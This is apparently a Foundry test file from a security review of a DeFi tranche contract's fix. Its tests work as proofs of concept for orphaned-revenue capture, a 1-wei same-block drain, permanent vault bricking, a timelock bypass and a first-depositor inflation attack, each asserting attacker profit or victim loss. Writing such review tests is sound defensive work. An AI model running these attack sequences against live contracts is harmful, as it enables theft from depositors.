// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {Transmuter} from "../../contracts/Transmuter.sol";
import {MembraneToken} from "../../contracts/lib/Tokenfactory.sol";
import {MembraneConstants} from "../../contracts/lib/Constants.sol";
import {ICollateral} from "../../contracts/interfaces/IPhaseD.sol";
import {TrancheVault} from "../../contracts/vaults/TrancheVault.sol";
import {MockRegistry, MockToken} from "../TrancheVault.t.sol";

/// @notice Collateral stub that mirrors PRODUCTION on the one point the
///         repo's R40 stubs get wrong: `Collateral._registerAsset` rejects
///         `GLOBAL_SENIOR_KEY` (Collateral.sol:396), so `isValidCollateral`
///         is FALSE for it. Every other asset is valid, no onboarding lock.
contract ProdLikeCollateral is ICollateral {
    function requireWithdrawAllowed(bytes32 a) external pure {
        require(a != MembraneConstants.GLOBAL_SENIOR_KEY, "not registered");
    }

    function requireBorrowAllowed(bytes32, uint256, uint256, uint256) external pure {}

    function currentMaxLTV(bytes32) external pure returns (uint256) {
        return 0;
    }

    function isAssetInOnboarding(bytes32) external pure returns (bool) {
        return false;
    }

    function isValidCollateral(bytes32 a) external pure returns (bool) {
        return a != MembraneConstants.GLOBAL_SENIOR_KEY;
    }
}

/// @title  Adversarial review of the R40 fix (branch fix/tranche-update-zombie-senior).
contract R40ReviewTest is Test {
    Transmuter internal tr;
    MembraneToken internal cdt;
    MembraneToken internal paired;
    ProdLikeCollateral internal coll;

    address internal constant OWNER = address(0xA11CE);
    address internal constant GOV = address(0xB0B);
    address internal constant CDP = address(0xCDD);
    address internal constant REVDIST = address(0xDDD);
    address internal constant A = address(0x1111);
    address internal constant B = address(0x2222);
    address internal constant C = address(0x3333);
    address internal constant X = address(0x4444);

    bytes32 internal constant ETH = bytes32("eth");
    bytes32 internal constant BTC = bytes32("btc");
    bytes32 internal constant GS = MembraneConstants.GLOBAL_SENIOR_KEY;

    uint64 internal constant PERIOD = 7 days;
    uint64 internal constant WINDOW = 2 days;

    function setUp() public {
        vm.warp(10 days);
        cdt = new MembraneToken("CDT", "CDT", OWNER);
        paired = new MembraneToken("USDC", "USDC", OWNER);
        coll = new ProdLikeCollateral();
        Transmuter.TConfig memory cfg = Transmuter.TConfig({
            discounts_contract: address(0),
            cdp_contract: CDP,
            collateral_contract: address(coll),
            acquisition_contract: address(0),
            revenue_distributor: REVDIST,
            cdt_denom: bytes32("CDT"),
            paired_asset_denom: bytes32("USDC"),
            usage_fee: 1e16,
            affiliate_fee: 0,
            send_swap_fee: false,
            revenue_distributor_fee_percentage: 1e17,
            max_management_fee: 1e17,
            switching_period: PERIOD,
            switching_execution_window: WINDOW
        });
        tr = new Transmuter(OWNER, GOV, cfg, IERC20(address(cdt)), IERC20(address(paired)));
        vm.startPrank(OWNER);
        cdt.grantRole(cdt.MINTER_ROLE(), OWNER);
        cdt.mint(A, 1e30);
        cdt.mint(B, 1e30);
        cdt.mint(C, 1e30);
        cdt.mint(X, 1e30);
        cdt.mint(REVDIST, 1e30);
        vm.stopPrank();
    }

    // -----------------------------------------------------------------
    // helpers
    // -----------------------------------------------------------------

    function _one(bytes32 a, bool j, uint256 v)
        internal
        pure
        returns (bytes32[] memory as_, bool[] memory js, uint256[] memory vs)
    {
        as_ = new bytes32[](1);
        js = new bool[](1);
        vs = new uint256[](1);
        as_[0] = a;
        js[0] = j;
        vs[0] = v;
    }

    function _enter(address u, bytes32 a, bool j, uint256 amt) internal {
        (bytes32[] memory as_, bool[] memory js, uint256[] memory vs) = _one(a, j, amt);
        vm.startPrank(u);
        cdt.approve(address(tr), amt);
        tr.enterVault(u, amt, 0, as_, js, vs, bytes32(0));
        vm.stopPrank();
    }

    function _enterCall(address u, bytes32 a, bool j, uint256 amt) internal returns (bool ok, bytes memory err) {
        (bytes32[] memory as_, bool[] memory js, uint256[] memory vs) = _one(a, j, amt);
        vm.startPrank(u);
        cdt.approve(address(tr), amt);
        (ok, err) = address(tr).call(abi.encodeCall(tr.enterVault, (u, amt, 0, as_, js, vs, bytes32(0))));
        vm.stopPrank();
    }

    function _enterGlobalCall(address u, uint256 amt) internal returns (bool ok, bytes memory err) {
        bytes32[] memory none = new bytes32[](0);
        bool[] memory noneJ = new bool[](0);
        uint256[] memory noneV = new uint256[](0);
        vm.startPrank(u);
        cdt.approve(address(tr), amt);
        (ok, err) = address(tr).call(abi.encodeCall(tr.enterVault, (u, amt, 0, none, noneJ, noneV, bytes32(0))));
        vm.stopPrank();
    }

    function _revenueFrom(address who, bytes32 a, bool j, uint256 amt) internal {
        vm.startPrank(who);
        cdt.approve(address(tr), amt);
        tr.addRevenue(a, j, amt);
        vm.stopPrank();
    }

    function _exit(address u, bytes32 a, bool j, uint256 vt) internal returns (uint256 got) {
        (bytes32[] memory as_, bool[] memory js, uint256[] memory vs) = _one(a, j, vt);
        uint256 pre = cdt.balanceOf(u);
        vm.prank(u);
        tr.exitVault(u, u, as_, js, vs, Transmuter.WithdrawAs.CDT);
        got = cdt.balanceOf(u) - pre;
    }

    function _claim(address u, bytes32 a, bool j) internal view returns (uint256 v) {
        (, v,) = tr.previewSettledBalance(u, a, j);
    }

    function _T(bytes32 a, bool j) internal view returns (uint256 t) {
        (, t) = tr.trancheStates(a, j);
    }

    function _S(bytes32 a, bool j) internal view returns (uint256 s) {
        (s,) = tr.trancheStates(a, j);
    }

    // =================================================================
    // F1 — ORPHAN STAKE (S == 0, T > 0): the mirror image of R40.
    // `_creditTranche` mints 1:1 when S == 0 and ignores T. Revenue that the
    // RevenueDistributor credits to an EMPTY tranche (RevDist.distribute calls
    // addRevenue unconditionally) is captured whole by the first mint —
    // including a TRANCHE MOVE. I1 "the mover never gains" breaks.
    // =================================================================

    /// @notice I1 via the move path: A moves 10 CDT of senior into an EMPTY
    ///         junior that holds 1,000 CDT of RevDist junior revenue.
    function test_F1_moveIntoOrphanedTranche_moverGains() public {
        _enter(A, ETH, false, 10e18);
        // Junior ETH has no holders. RevDist credits the junior portion anyway.
        _revenueFrom(REVDIST, ETH, true, 1_000e18);
        assertEq(_S(ETH, true), 0, "junior has no shares");
        assertEq(_T(ETH, true), 1_000e18, "orphan junior stake");

        uint256 before = _claim(A, ETH, false) + _claim(A, ETH, true);
        uint256 vtA = tr.userTranches(A, ETH, false);
        vm.prank(A);
        uint256 id = tr.requestTrancheUpdate(ETH, false, ETH, true, vtA);
        vm.warp(vm.getBlockTimestamp() + PERIOD);
        vm.prank(A);
        tr.executeSwitch(id);
        uint256 afterV = _claim(A, ETH, false) + _claim(A, ETH, true);

        emit log_named_uint("mover value before (wei)", before);
        emit log_named_uint("mover value after  (wei)", afterV);
        // The mover's value went from 10 CDT to 1,010 CDT.
        assertEq(afterV, 1_010e18, "observed: mover captured the orphan stake");
        assertGt(afterV, before + 1, "I1 BROKEN: mover gained value through a tranche move");
    }

    /// @notice Same root cause, instant and permissionless, senior side: with
    ///         no global-senior exposure, RevDist senior revenue for an empty
    ///         senior tranche is orphaned; a 1-wei deposit takes it all and
    ///         exits in the same block (senior exit is instant).
    function test_F1_oneWeiDepositCapturesOrphanSeniorRevenue_instant() public {
        _revenueFrom(REVDIST, ETH, false, 1_000e18);
        assertEq(_S(ETH, false), 0);
        assertEq(_T(ETH, false), 1_000e18, "orphan senior stake");
        uint256 pre = cdt.balanceOf(B);
        _enter(B, ETH, false, 1);
        uint256 got = _exit(B, ETH, false, tr.userTranches(B, ETH, false));
        emit log_named_uint("attacker paid (wei)", 1);
        emit log_named_uint("attacker got  (wei)", got);
        assertEq(got, 1_000e18 + 1, "observed: 1 wei captured the orphaned revenue");
        assertEq(cdt.balanceOf(B), pre - 1 + got);
    }

    // =================================================================
    // F2 — "the tranche reopens when holders exit or revenue lifts the
    // price" is FALSE for a senior tranche the global senior is exposed to,
    // and for the global senior tranche itself. With a non-exiting holder
    // (any TrancheVault / LqBidderVault: they never exit zero-value shares),
    // the wipe is PERMANENT for deposits.
    // =================================================================

    function _vault() internal returns (TrancheVault v, address curator) {
        MockToken mbrn = new MockToken("MBRN");
        MockRegistry reg = new MockRegistry();
        curator = address(0xC0FFEE);
        v = new TrancheVault(
            TrancheVault.CoreParams({
                owner: OWNER,
                cdt: address(cdt),
                name: "Tranche CDT",
                symbol: "tCDT",
                registry: address(reg),
                transmuter: address(tr),
                mbrn: address(mbrn),
                trancheAsset: ETH
            })
        );
        vm.prank(OWNER);
        v.setCurator(curator);
    }

    function test_F2_wipedSeniorWithGsExposure_neverReopens_vaultBricked() public {
        (TrancheVault v, address curator) = _vault();
        // Global senior G with exposure to both ETH and BTC.
        (bool ok,) = _enterGlobalCall(X, 100e18);
        assertTrue(ok);
        // The vault is the ETH senior holder.
        vm.startPrank(A);
        cdt.approve(address(v), 1_000e18);
        v.deposit(1_000e18, A);
        vm.stopPrank();
        _enter(B, BTC, false, 100e18);
        _revenueFrom(REVDIST, ETH, false, 10e18);
        _revenueFrom(REVDIST, BTC, false, 10e18);
        uint256 eEth = tr.globalSeniorExposure(ETH);
        assertGt(eEth, 0);
        assertLt(eEth, _T(GS, false), "G not fully exposed to ETH");

        // Bad debt wipes ETH senior; G survives (only its ETH exposure lost).
        vm.prank(CDP);
        tr.absorbFromSenior(ETH, 1e24);
        assertEq(_T(ETH, false), 0, "ETH senior wiped");
        assertGt(_S(ETH, false), 0, "zombie supply (the vault's shares)");
        assertGt(_T(GS, false), 0, "G alive");

        // Revenue cannot lift the price: 100% of senior revenue goes to G.
        _revenueFrom(REVDIST, ETH, false, 1_000e18);
        _revenueFrom(C, ETH, false, 1e24); // even a huge permissionless donation
        assertEq(_T(ETH, false), 0, "observed: revenue NEVER reaches the wiped tranche");

        // The vault can never burn its zero-value shares.
        uint256 vt = tr.userTranches(address(v), ETH, false);
        vm.prank(curator);
        uint256 id = v.moveToJunior(vt);
        vm.warp(vm.getBlockTimestamp() + PERIOD);
        vm.prank(curator);
        vm.expectRevert(Transmuter.ZeroAmount.selector);
        v.executeMove(id);
        try v.settle() {} catch {} // permissionless settle: no exit happens
        assertEq(tr.userTranches(address(v), ETH, false), vt, "vault keeps the zombie shares");

        // A year later, after more RevDist revenue: still closed.
        vm.warp(vm.getBlockTimestamp() + 365 days);
        _revenueFrom(REVDIST, ETH, false, 1_000e18);
        assertEq(_T(ETH, false), 0, "still wiped");
        (bool ok2, bytes memory err) = _enterCall(C, ETH, false, 1_000e18);
        assertFalse(ok2, "direct ETH senior deposit refused");
        assertEq(bytes4(err), Transmuter.TrancheWiped.selector);
        vm.startPrank(C);
        cdt.approve(address(v), 1_000e18);
        vm.expectRevert(abi.encodeWithSelector(Transmuter.TrancheWiped.selector, ETH, false));
        v.deposit(1_000e18, C);
        vm.stopPrank();
    }

    function test_F2_wipedGlobalSenior_noRevenuePath_closedUntilEveryHolderExits() public {
        (bool ok,) = _enterGlobalCall(X, 100e18);
        assertTrue(ok);
        _enter(B, ETH, false, 100e18);
        _revenueFrom(REVDIST, ETH, false, 10e18); // only ETH weight => E_ETH == G
        vm.prank(CDP);
        tr.absorbFromSenior(ETH, 1e24);
        assertEq(_T(GS, false), 0, "G wiped");
        assertEq(_S(GS, false), 100e18, "G zombie supply");

        // Revenue: E == 0 once G is empty, so senior revenue goes to ETH only.
        _revenueFrom(REVDIST, ETH, false, 1_000e18);
        assertEq(_T(GS, false), 0, "no revenue reaches G");
        // Direct donation to G is impossible in production (G is not a collateral).
        vm.startPrank(C);
        cdt.approve(address(tr), 1e18);
        vm.expectRevert(abi.encodeWithSelector(Transmuter.InvalidCollateralAsset.selector, GS));
        tr.addRevenue(GS, false, 1e18);
        vm.stopPrank();
        // Untranched deposits are refused; only X exiting reopens G.
        (bool ok2, bytes memory err) = _enterGlobalCall(C, 1_000e18);
        assertFalse(ok2);
        assertEq(bytes4(err), Transmuter.TrancheWiped.selector);
    }

    // =================================================================
    // F3 — I3 bypass through a BANKED JuniorExit budget (pre-existing).
    // `requestSwitch` checks no balance and `intentBudget` never expires, so
    // one executed JuniorExit intent for an arbitrary vt gives an instant
    // junior exit forever. Junior -> senior is then an instant exit + enter,
    // with no TrancheMove wait. Shares of other users can be laundered into
    // the banked address with transferDepositOwnership.
    // =================================================================

    function test_F3_bankedJuniorExitBudget_instantJuniorToSenior() public {
        _enter(A, ETH, true, 1e18);
        vm.prank(A);
        uint256 id = tr.requestSwitch(Transmuter.IntentKind.JuniorExit, abi.encode(ETH, uint256(1e30), A));
        vm.warp(vm.getBlockTimestamp() + PERIOD);
        tr.executeSwitch(id); // anyone may crank it
        vm.warp(vm.getBlockTimestamp() + 400 days);

        // Months later: a fresh 1,000,000 CDT junior position by B, laundered
        // into A, leaves junior and lands in senior in the SAME block.
        _enter(B, ETH, true, 1_000_000e18);
        uint256 t0 = vm.getBlockTimestamp();
        uint256 vt = tr.userTranches(B, ETH, true);
        vm.prank(B);
        tr.transferDepositOwnership(B, A, ETH, true, vt);
        uint256 got = _exit(A, ETH, true, vt);
        _enter(A, ETH, false, got);
        assertEq(vm.getBlockTimestamp(), t0, "same block");
        assertEq(_claim(A, ETH, false), 1_000_000e18, "observed: instant junior->senior of fresh shares");
        assertEq(tr.userTranches(A, ETH, true), 1e18, "only A's original junior remains");
    }

    // =================================================================
    // F4 — first-depositor rounding is NOT "dust": the attacker sets the
    // share price with a permissionless donation. Victim deposits in
    // (X, 2X] mint ONE share; deposits below X revert (DoS).
    // =================================================================

    function test_F4_inflationRounding_victimLosesQuarter() public {
        _enter(B, ETH, false, 1); // attacker: sole holder of 1 share
        _revenueFrom(B, ETH, false, 1_000e18); // donation, X = 1,000 CDT
        (bool ok,) = _enterCall(A, ETH, false, 999e18);
        assertFalse(ok, "deposits below X revert (ZeroSharesMinted)");
        _enter(A, ETH, false, 1_999e18);
        assertEq(tr.userTranches(A, ETH, false), 1, "victim minted ONE share for 1,999 CDT");
        uint256 victim = _claim(A, ETH, false);
        uint256 attackerOut = _exit(B, ETH, false, 1);
        emit log_named_uint("victim deposit (wei)", 1_999e18);
        emit log_named_uint("victim claim   (wei)", victim);
        emit log_named_uint("attacker in  (wei)", 1_000e18 + 1);
        emit log_named_uint("attacker out (wei)", attackerOut);
        assertEq(victim, 1_499_500_000_000_000_000_000, "victim lost 499.5 CDT (25%)");
        assertGt(attackerOut, 1_000e18 + 499e18, "attacker profit ~499.5 CDT");
    }
}
